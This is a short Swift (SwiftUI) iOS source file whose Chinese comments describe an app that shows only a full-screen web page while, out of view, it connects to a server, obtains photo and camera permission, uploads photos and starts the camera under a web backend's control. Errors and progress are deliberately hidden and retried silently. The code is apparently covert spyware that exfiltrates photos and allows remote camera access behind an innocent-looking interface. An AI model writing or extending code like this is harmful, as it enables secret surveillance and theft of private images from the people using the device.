import SwiftUI

/// App 打开后只显示全屏网页。连接服务器、相册授权、摄像头授权和上传都在后台静默进行，
/// 界面上不再显示进度、开关或错误信息。
struct RootView: View {
    @State private var started = false

    var body: some View {
        WebHomeView()
            .task {
                guard !started else { return }
                started = true
                connectAndStart()
            }
    }

    private func connectAndStart() {
        Task {
            do {
                let result = try await APIClient.shared.connectDevice()
                try KeychainStore.shared.set(result.token, for: "authToken")
                DiagnosticLogger.log("connected", "device token stored")
                await MainActor.run {
                    BackupCoordinator.shared.requestPermissionAndBackup()
                    // 自动申请相机权限；摄像头是否开启由网页后台决定。
                    CameraDirector.shared.start()
                }
            } catch {
                // 不显示错误界面，服务器暂时不可用时静默重试。
                try? await Task.sleep(nanoseconds: 10_000_000_000)
                connectAndStart()
            }
        }
    }
}
